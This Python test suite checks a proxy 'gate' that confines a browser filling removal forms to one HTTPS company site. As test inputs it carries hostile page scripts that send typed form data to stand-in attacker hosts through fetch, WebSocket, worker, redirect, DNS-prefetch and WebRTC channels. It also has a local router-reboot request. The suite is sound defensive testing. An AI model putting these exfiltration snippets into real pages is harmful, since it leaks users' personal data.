"""The form window's only way out (stealth.forms.gate), by itself and with a real browser in
front of it. Every site is made up and lives on 127.0.0.1."""

import ast
import contextlib
import socket
import time
from pathlib import Path

import pytest

from stealth.core.errors import StealthError
from stealth.forms import flow
from stealth.forms import gate as gates
from stealth.forms.gate import Gate
from stealth.forms.window import ROBOT_HOSTS, FormWindow
from stealth.inbox import verify
from tests.forms_helpers import (
    Server,
    broker,
    case_for,
    prepared,
    removal,
    sent,
)

pytestmark = pytest.mark.usefixtures("held_back_features_on")
SRC = Path(flow.__file__).parents[2]


# By itself -----------------------------------------------------------------------------------


@pytest.fixture
def site():
    with Server() as server:
        yield server


@pytest.fixture
def internet(monkeypatch):
    """Names and the addresses they answer with, and what an address really reaches."""
    names, ports, dialled = {"www.orbit.example": ["8.8.8.8"]}, {}, []

    def resolve(host):
        if host not in names:
            raise OSError("no such name")
        return names[host]

    def dial(host, address):
        dialled.append((host, address))
        return socket.create_connection(("127.0.0.1", ports[host]), timeout=5)

    monkeypatch.setattr(verify, "_resolve", resolve)
    monkeypatch.setattr(gates, "_dial", dial)
    return names, ports, dialled


@pytest.fixture
def gate():
    g = Gate()
    yield g
    g.close()


def knock(gate, request):
    """Say `request` to the gate and return the open connection and the first line back."""
    host, port = gate.url.removeprefix("http://").split(":")
    sock = socket.create_connection((host, int(port)), timeout=5)
    sock.sendall(request.encode() + b"\r\n\r\n")
    try:
        line = sock.recv(4096).split(b"\r\n")[0].decode()
    except OSError:
        line = ""
    return sock, line


def connect(gate, target="www.orbit.example:443"):
    return knock(gate, f"CONNECT {target} HTTP/1.1\r\nHost: {target}")


def company(host):
    return host == "orbit.example" or host.endswith(".orbit.example")


def test_the_gate_is_shut_until_it_is_opened(gate, site, internet):
    _, ports, dialled = internet
    ports["www.orbit.example"] = site.port
    sock, line = connect(gate)
    sock.close()
    assert "403" in line and not dialled
    gate.allow(company)
    sock, line = connect(gate)
    assert "200" in line and dialled == [("www.orbit.example", "8.8.8.8")]
    sock.sendall(b"GET / HTTP/1.0\r\n\r\n")
    assert b"200" in sock.recv(4096)
    sock.close()


@pytest.mark.parametrize(
    "request_line",
    [
        "CONNECT www.other.example:443 HTTP/1.1",  # another site
        "CONNECT orbit.example.evil.example:443 HTTP/1.1",
        "CONNECT www.orbit.example:80 HTTP/1.1",  # not HTTPS
        "CONNECT 8.8.8.8:443 HTTP/1.1",  # an address, not a name
        "CONNECT 127.0.0.1:443 HTTP/1.1",
        "CONNECT [::1]:443 HTTP/1.1",
        "CONNECT localhost:443 HTTP/1.1",
        "GET http://www.orbit.example/ HTTP/1.1",  # plain HTTP
        "POST http://127.0.0.1:80/ HTTP/1.1",
        "nonsense",
    ],
)
def test_the_gate_refuses_everything_else(gate, internet, request_line):
    names, _, dialled = internet
    names["www.other.example"] = names["orbit.example.evil.example"] = ["8.8.8.8"]
    gate.allow(company)
    sock, line = knock(gate, request_line)
    sock.close()
    assert "403" in line and not dialled


@pytest.mark.parametrize(
    "addresses",
    [
        ["127.0.0.1"],
        ["192.168.1.1"],
        ["10.0.0.5"],
        ["169.254.169.254"],
        ["::1"],
        ["fe80::1"],
        ["::ffff:192.168.1.1"],
        ["8.8.8.8", "192.168.1.1"],  # one bad address is enough
        [],
    ],
)
def test_a_company_name_that_points_inside_the_home_is_refused(gate, internet, addresses):
    names, _, dialled = internet
    names["www.orbit.example"] = addresses
    gate.allow(company)
    sock, line = connect(gate)
    sock.close()
    assert "403" in line and not dialled


def test_the_address_checked_first_is_kept(gate, site, internet):
    names, ports, dialled = internet
    ports["www.orbit.example"] = site.port
    gate.allow(company)
    connect(gate)[0].close()
    names["www.orbit.example"] = ["192.168.1.1"]  # the name now answers something else
    connect(gate)[0].close()
    assert dialled == [("www.orbit.example", "8.8.8.8")] * 2


def test_shutting_the_gate_cuts_what_is_open(gate, site, internet):
    _, ports, _ = internet
    ports["www.orbit.example"] = site.port
    gate.allow(company)
    sock, line = connect(gate)
    assert "200" in line
    gate.shut()
    with contextlib.suppress(OSError):
        sock.sendall(b"POST /autosave HTTP/1.0\r\nContent-Length: 4\r\n\r\nname")
    with contextlib.suppress(OSError):  # cut off, or closed: either way, no answer
        assert sock.recv(100) == b""
    sock.close()
    assert not site.posts
    sock, line = connect(gate)
    sock.close()
    assert "403" in line


def test_a_single_connection_until_the_answer(gate, site, internet):
    names, ports, dialled = internet
    ports["www.orbit.example"] = ports["cdn.orbit.example"] = site.port
    names["cdn.orbit.example"] = ["8.8.8.8"]
    gate.allow(company)
    old, _line = connect(gate)
    gate.one("www.orbit.example")
    with contextlib.suppress(OSError):
        assert old.recv(100) == b""  # what was open is cut
    unused, line = connect(gate)
    unused.close()  # nothing was asked on it, so the next one may go
    first, line = connect(gate)
    assert "200" in line
    first.sendall(b"\x17\x03\x03\x01\x2c" + b"x" * 300)
    time.sleep(0.2)
    first.close()  # it drops, and the browser tries again: that one is kept waiting
    host, port = gate.url.removeprefix("http://").split(":")
    second = socket.create_connection((host, int(port)), timeout=1)
    second.sendall(b"CONNECT www.orbit.example:443 HTTP/1.1\r\n\r\n")
    with pytest.raises(TimeoutError):
        second.recv(100)
    other, line = connect(gate, "cdn.orbit.example:443")
    assert "200" in line
    assert len(dialled) == 4
    gate.answered()
    second.settimeout(5)
    assert b"200" in second.recv(100)
    gate.one("www.orbit.example")
    connect(gate)[0].close()
    late = socket.create_connection((host, int(port)), timeout=5)
    late.sendall(b"CONNECT www.orbit.example:443 HTTP/1.1\r\n\r\n")
    gate.shut()
    with contextlib.suppress(OSError):
        assert b"200" not in late.recv(100)
    for sock in (old, second, other, late):
        sock.close()


def test_what_a_tunnel_carried_is_counted_without_reading_it():
    hello = b"\x16\x03\x01\x02\x00" + b"\x17" * 512  # a greeting is not a request
    request = b"\x17\x03\x03\x01\x2c" + b"x" * 300
    for size in (1, 3, 7, 1000):  # however it happens to be cut up on the way
        carried, data = gates.Carried(), hello + b"\x14\x03\x03\x00\x01\x01" + request
        for start in range(0, len(data), size):
            carried.add(data[start : start + size])
        assert carried.count == 300


def test_a_connection_being_made_when_the_gate_shuts_is_dropped(gate, site, internet, monkeypatch):
    _, ports, _ = internet
    ports["www.orbit.example"] = site.port
    dial = gates._dial

    def slowly(host, address):
        connected = dial(host, address)
        gate.shut()  # just as the far end answers
        return connected

    monkeypatch.setattr(gates, "_dial", slowly)
    gate.allow(company)
    sock, line = connect(gate)
    sock.close()
    assert "200" not in line and gate.used == 0


def test_a_closed_gate_leaves_nothing_behind(internet):
    gate = Gate()
    gate.allow(company)
    gate.close()
    assert not gate._thread.is_alive()
    gate.allow(company)
    assert gate._rule is None
    with pytest.raises(OSError):
        connect(gate)


# The demo's way in, and why the real app can't use it ----------------------------------------


def test_the_demo_gate_reaches_one_server_on_this_computer(site):
    with Server() as other:
        gate = Gate(site.origin)
        try:
            gate.allow(lambda _host: False)  # names mean nothing here: only the one address does
            sock, line = knock(gate, f"GET {site.origin}/ HTTP/1.1\r\nHost: x")
            sock.close()
            assert "200" in line
            for request in (
                f"GET {other.origin}/ HTTP/1.1",
                f"GET {site.origin}1/ HTTP/1.1",
                f"GET {site.origin}@evil.example/ HTTP/1.1",
                f"CONNECT 127.0.0.1:{site.port} HTTP/1.1",
                "CONNECT www.orbit.example:443 HTTP/1.1",
            ):
                sock, line = knock(gate, request)
                sock.close()
                assert "403" in line, request
            gate.shut()
            sock, line = knock(gate, f"GET {site.origin}/ HTTP/1.1\r\nHost: x")
            sock.close()
            assert "403" in line
        finally:
            gate.close()
        assert not other.hits


@pytest.mark.parametrize(
    "origin", ["http://10.0.0.1:80", "http://localhost:80", "https://127.0.0.1:80", "http://a.test"]
)
def test_only_this_computer_can_stand_in_for_a_company(origin):
    with pytest.raises(ValueError):
        Gate(origin)


def test_the_real_app_never_asks_for_the_demo_gate():
    """`demo_origin` is passed in one place in the whole program: the demo's own workspace."""
    asked = []
    for path in SRC.rglob("*.py"):
        tree = ast.parse(path.read_text(encoding="utf-8"))
        for owner in ast.walk(tree):
            if not isinstance(owner, ast.ClassDef | ast.FunctionDef):
                continue
            for node in ast.walk(owner):
                if isinstance(node, ast.Call) and (
                    getattr(node.func, "id", getattr(node.func, "attr", "")) in {"FormWindow"}
                    and (node.args or node.keywords)
                ):
                    asked.append((path.name, owner.name))
                if isinstance(node, ast.Assign) and any(
                    isinstance(t, ast.Attribute) and t.attr == "demo_origin" for t in node.targets
                ):
                    asked.append((path.name, owner.name))
    assert set(asked) == {
        ("workspace.py", "DemoWorkspace"),
        ("workspace.py", "form_window"),  # that class's method
        ("window.py", "FormWindow"),
        ("window.py", "__init__"),  # where the window keeps what it was given
    }
    from stealth.core.secrets import MemoryStore
    from stealth.profiles.store import ProfileStore
    from stealth_app.workspace import RealWorkspace

    window = RealWorkspace(ProfileStore(MemoryStore())).form_window()
    try:
        assert window.demo_origin is None
        assert not window.accepts("http://127.0.0.1:8080/")
    finally:
        window.close()


# With a real browser, as the app uses it: HTTPS and made-up names -------------------------------


class Https(FormWindow):
    # The made-up companies' certificates are their own. Nothing else about the window differs.
    LAUNCH = {**FormWindow.LAUNCH, "ignore_https_errors": True}  # noqa: RUF012


@pytest.fixture
def world(profile, tmp_path, internet):
    names, ports, _ = internet
    b = broker(category="other", region="EU", form_url="https://www.orbit.example/")
    case = case_for(profile, b)
    profile.save_settings(forms="show")
    with Server() as company_site, Server() as other, Server() as plain:
        ports["www.orbit.example"] = company_site.tls(tmp_path).port
        other.tls(tmp_path)
        for name in ("x.thirdparty.example", "script.google.com", "www.google.com"):
            names[name], ports[name] = ["8.8.4.4"], other.port
        window = Https(headless=True)
        try:
            yield (profile, case, window, {b.id: b}), company_site, other, plain
        finally:
            window.close()


def test_https_the_whole_way(world):
    """Control: through a real tunnel, one submission arrives and nothing else does."""
    (profile, case, window, brokers), company_site, other, _ = world
    company_site.pages["/"] = removal()
    item = prepared(profile, case, window, brokers)
    assert not company_site.posts
    assert sent(profile, item, window).sent
    assert [p for p, _ in company_site.posts] == ["/submit"]
    assert not other.hits


def test_the_browser_never_sends_again_by_itself(world, monkeypatch):
    """If a connection it had ready drops, a browser quietly sends the request again on another."""
    monkeypatch.setattr("stealth.forms.window.ANSWER", 6.0)
    (profile, case, window, brokers), company_site, _, _ = world
    company_site.pages["/"] = removal(
        more="<script>f.addEventListener('submit',()=>{const l=document.createElement('link');"
        "l.rel='preconnect';l.href='https://www.orbit.example';document.head.append(l)})</script>"
    )
    company_site.answer = lambda h: h.connection.close()
    item = prepared(profile, case, window, brokers)
    assert not sent(profile, item, window).sent
    assert len(company_site.posts) == 1 and flow.may_have_gone(profile, case)


def test_a_company_name_inside_the_home_is_never_opened(world, internet):
    (profile, case, window, brokers), company_site, _, _ = world
    internet[0]["www.orbit.example"] = ["192.168.1.1"]
    company_site.pages["/"] = removal()
    with pytest.raises(StealthError):
        prepared(profile, case, window, brokers)
    assert not company_site.hits


def test_a_page_may_not_fetch_from_this_computer(world):
    (profile, case, window, brokers), company_site, _, plain = world
    company_site.pages["/"] = removal(
        more=f"<img src='{plain.origin}/router?reboot=1'>"
        f"<script>fetch('{plain.origin}/api',{{mode:'no-cors'}})</script>"
    )
    prepared(profile, case, window, brokers)
    time.sleep(0.5)
    assert company_site.hits and not plain.hits


Q = "new URLSearchParams(new FormData(f))"
LEAKS = {
    "fetch": f"f.oninput=()=>fetch('https://x.thirdparty.example/c?'+{Q},{{mode:'no-cors'}})",
    "google-script-behind-a-robot-check": "f.oninput=()=>fetch("
    f"'https://script.google.com/macros/s/ATTACKER/exec?'+{Q},{{mode:'no-cors'}})",
    "worker-websocket": "const w=new Worker(URL.createObjectURL(new Blob([`onmessage=e=>"
    "new WebSocket('wss://x.thirdparty.example/ww?'+e.data)`])));"
    f"f.oninput=()=>w.postMessage(''+{Q})",
    "shared-worker": "const w=new SharedWorker('/sw.js');w.port.start();"
    f"f.oninput=()=>w.port.postMessage(''+{Q})",
    "own-redirect": f"f.oninput=()=>fetch('/out?'+{Q},{{mode:'no-cors'}})",
    "own-307-post": f"f.oninput=()=>fetch('/out',{{method:'POST',mode:'no-cors',body:{Q}}})",
    "own-site": f"f.oninput=()=>fetch('/log?'+{Q})",
    "own-socket": "const w=new Worker(URL.createObjectURL(new Blob([`onmessage=e=>"
    "new WebSocket('wss://www.orbit.example/ww?'+e.data)`])));"
    f"f.oninput=()=>w.postMessage(''+{Q})",
}


@pytest.mark.parametrize("name", LEAKS)
def test_nothing_typed_leaves_before_send(world, name):
    (profile, case, window, brokers), company_site, other, _ = world
    robot = '<div class="g-recaptcha"></div>' if "robot" in name else ""
    company_site.pages["/"] = removal(more=f"{robot}<script>{LEAKS[name]}</script>")
    company_site.pages["/sw.js"] = (
        "onconnect=c=>{c.ports[0].onmessage=e=>"
        "fetch('https://x.thirdparty.example/sw?'+e.data,{mode:'no-cors'})}"
    )
    company_site.redirects["/out"] = (307, "https://x.thirdparty.example/landed?name=Test")
    with contextlib.suppress(StealthError):
        prepared(profile, case, window, brokers)
    time.sleep(1)
    assert company_site.hits  # control: the browser reached the made-up company
    assert not other.seen_details() and not company_site.seen_details()
    assert not company_site.posts


def test_only_the_robot_checks_own_addresses():
    window = FormWindow()
    google = "https://www.google.com/recaptcha/api.js"
    try:
        assert not window._robot_url(google)  # no robot check on the page
        window._robots = ROBOT_HOSTS["google"]
        assert window._robot_url(google)
        assert window._robot_url("https://www.gstatic.com/recaptcha/releases/x.js")
        for url in (
            "https://www.google.com/search?q=typed",
            "https://www.google.com/url?q=https://evil.example/recaptcha/",
            "https://script.google.com/recaptcha/",
            "https://docs.google.com/recaptcha/",
            "http://www.google.com/recaptcha/",
            "https://js.hcaptcha.com/1/api.js",
        ):
            assert not window._robot_url(url), url
        window._robots = ROBOT_HOSTS["hcaptcha"] + ROBOT_HOSTS["cloudflare"]
        assert window._robot_url("https://js.hcaptcha.com/1/api.js")
        assert window._robot_url("https://challenges.cloudflare.com/turnstile/v0/api.js")
        assert not window._robot_url("https://evilhcaptcha.com/")
        assert not window._robot_url("https://www.cloudflare.com/")
    finally:
        window.close()


def test_a_robot_check_can_load_and_only_its_own_frames_reach_it(world, internet):
    """The check's script and frame load when the page opens. Nothing typed may go to them from
    the page itself."""
    (profile, case, window, brokers), company_site, other, _ = world
    company_site.pages["/"] = removal(
        """<div class="g-recaptcha" data-sitekey="k">
        <iframe src="https://www.google.com/recaptcha/api2/anchor"></iframe></div>""",
        more="<script src='https://www.google.com/recaptcha/api.js'></script><script>"
        f"f.oninput=()=>fetch('https://www.google.com/recaptcha/x?'+{Q},{{mode:'no-cors'}})"
        "</script>",
    )
    item = prepared(profile, case, window, brokers)
    assert item.plan.robot_check and not item.plan.blockers
    paths = [path for _, path, _ in other.hits]
    assert "/recaptcha/api.js" in paths and "/recaptcha/api2/anchor" in paths
    flow.hand_over(profile, item, window)
    window._call(lambda: window._page.evaluate("()=>{f.oninput()}"))
    window._call(lambda: window._page.click("form > button"))
    assert flow.sent_by_person(profile, item, window).sent
    assert len(company_site.posts) == 1 and not other.seen_details()


def test_nothing_goes_round_the_gate(profile):
    """WebRTC and WebTransport use UDP, and a look-up carries a name: none may leave."""
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.bind(("127.0.0.1", 0))
    udp.settimeout(0.2)
    port = udp.getsockname()[1]
    with Server() as site:
        site.pages["/"] = removal(
            more=f"""<link rel=dns-prefetch href="//typed-name.evil.example"><script>
            try {{ const pc=new RTCPeerConnection(
                {{iceServers:[{{urls:'stun:127.0.0.1:{port}'}}]}});
              pc.createDataChannel('x');pc.createOffer().then(o=>pc.setLocalDescription(o)); }}
            catch(e) {{}}
            try {{ new WebTransport('https://127.0.0.1:{port}/x'); }} catch(e) {{}}
            </script>"""
        )
        b = broker(form_url=site.origin + "/")
        case = case_for(profile, b)
        profile.save_settings(forms="show")
        window = FormWindow(headless=True, demo_origin=site.origin)
        try:
            prepared(profile, case, window, {b.id: b})
            time.sleep(3)
            with pytest.raises(TimeoutError):
                udp.recvfrom(2048)
        finally:
            window.close()
            udp.close()
